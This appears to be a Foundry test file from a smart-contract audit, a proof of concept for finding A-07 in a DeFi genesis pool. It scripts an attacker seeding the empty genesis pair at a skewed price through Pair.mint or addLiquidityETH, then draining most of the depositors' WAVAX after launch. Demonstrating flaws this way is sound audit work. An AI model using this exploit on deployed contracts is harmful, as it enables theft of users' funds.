// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import {PairFactory} from "contracts/factories/PairFactory.sol";
import {PairGenerator} from "contracts/PairGenerator.sol";
import {Pair} from "contracts/Pair.sol";
import {RouterV2} from "contracts/RouterV2.sol";
import {GenesisPool} from "contracts/GenesisPool.sol";
import {FixedAuction} from "contracts/FixedAuction.sol";
import {CustomToken} from "contracts/CustomToken.sol";
import {WAVAX} from "contracts/WAVAX.sol";
import {IGenesisPoolBase} from "contracts/interfaces/IGenesisPoolBase.sol";

contract MockGaugeA7 {
    function depositsForGenesis(address, uint256, uint256 amt) external {
        address pair = GenesisPool(msg.sender).getLiquidityPoolInfo().pairAddress;
        require(Pair(pair).transferFrom(msg.sender, address(this), amt));
    }
}

/// A-07: the genesis-pair guard exists only in RouterV2.addLiquidity. Pair.mint (and RouterV2.addLiquidityETH)
/// let anyone holding a little native token seed the empty genesis pair at any price before launch;
/// the launch then adds the depositors' funds at that price and the seeder drains the funding side.
contract A07_GenesisPriceSeed is Test, IGenesisPoolBase {
    PairFactory factory;
    RouterV2 router;
    GenesisPool gp;
    CustomToken nativeT;
    WAVAX wavax;
    address pair;
    MockGaugeA7 gauge;
    address tokenOwner = address(0x0A7E);
    address depositor = address(0xD3F0);
    address attacker = address(0xBAD);

    function setUp() public {
        vm.warp(1_000_000 * 1800);
        PairGenerator gen = new PairGenerator();
        factory = new PairFactory();
        factory.initialize(address(gen));
        factory.setGenesisManager(address(this));
        wavax = new WAVAX();
        router = new RouterV2(address(factory), address(wavax), address(0), address(0), address(0), address(0));

        nativeT = new CustomToken("NAT", "NAT", 0);
        nativeT.mint(attacker, 10e18); // attacker holds a small amount of the native token
        vm.deal(depositor, 1000e18);
        vm.prank(depositor); wavax.deposit{value: 1000e18}();
        vm.deal(attacker, 2e18);

        FixedAuction auction = new FixedAuction();
        auction.initialize();
        gp = new GenesisPool(address(this), address(0x1234), tokenOwner, address(nativeT), address(wavax));
        nativeT.mint(address(gp), 1000e18);
        GenesisInfo memory gi = GenesisInfo({
            tokenOwner: tokenOwner, nativeToken: address(nativeT), fundingToken: address(wavax), stable: false,
            duration: 2 * 1800, threshold: 5000, supplyPercent: 10000, startPrice: 1e18, startTime: block.timestamp, maturityTime: 0
        });
        gp.setGenesisPoolInfo(gi, TokenAllocation(1000e18, 1000e18, 0, 0, 0), address(auction));

        pair = factory.createPair(address(nativeT), address(wavax), false);
        factory.setGenesisStatus(pair, true);
        gp.approvePool(pair);

        vm.prank(depositor); wavax.approve(address(gp), type(uint256).max);
        gp.depositToken(depositor, 1000e18);
        gauge = new MockGaugeA7();
        gp.transferIncentives(address(gauge), address(0x1), address(0x2));
        gp.setPoolStatus(PoolStatus.PRE_LAUNCH_DEPOSIT_DISABLED);
    }

    function test_A07_routerGuardOnlyOnAddLiquidity() public {
        vm.startPrank(attacker);
        nativeT.approve(address(router), type(uint256).max);
        wavax.deposit{value: 1e18}();
        wavax.approve(address(router), type(uint256).max);
        vm.expectRevert(bytes("NA"));
        router.addLiquidity(address(nativeT), address(wavax), false, 1e15, 1e18, 0, 0, attacker, block.timestamp);
        // the ETH sibling has no genesis check
        router.addLiquidityETH{value: 1e18}(address(nativeT), false, 1e15, 0, 0, attacker, block.timestamp);
        vm.stopPrank();
        assertGt(Pair(pair).totalSupply(), 0, "genesis pair seeded before launch");
    }

    function test_A07_seedPriceThenDrainDepositorFunding() public {
        uint256 attackerWavaxBefore = 1e18; // what the attacker spends (wrapped below)
        vm.startPrank(attacker);
        wavax.deposit{value: 1e18}();
        // direct Pair.mint: no genesis check at all
        nativeT.transfer(pair, 1e15);
        wavax.transfer(pair, 1e18);
        Pair(pair).mint(attacker); // price: 1 NAT = 1000 WAVAX (genesis price is 1:1)
        vm.stopPrank();

        // epoch flip: GenesisPoolManager._launchPool
        factory.setGenesisStatus(pair, false);
        gp.launch(address(router), 2 days);

        // the launch used only ~1 NAT; ~999 NAT the depositors paid for stay in GenesisPool with no exit
        assertGt(nativeT.balanceOf(address(gp)), 990e18, "native left stranded in GenesisPool");

        // attacker sells 9 NAT into the mispriced pool
        vm.startPrank(attacker);
        uint256 amtIn = 9e18;
        uint256 out = Pair(pair).getAmountOut(amtIn, address(nativeT));
        nativeT.transfer(pair, amtIn);
        (uint a0, uint a1) = Pair(pair).token0() == address(nativeT) ? (uint(0), out) : (out, uint(0));
        Pair(pair).swap(a0, a1, attacker, "");
        vm.stopPrank();

        uint256 gained = wavax.balanceOf(attacker);
        emit log_named_uint("attacker WAVAX out", gained);
        assertGt(gained, 800e18, "attacker extracted most of the depositors' funding");
        assertGt(gained, attackerWavaxBefore * 100);
    }
}
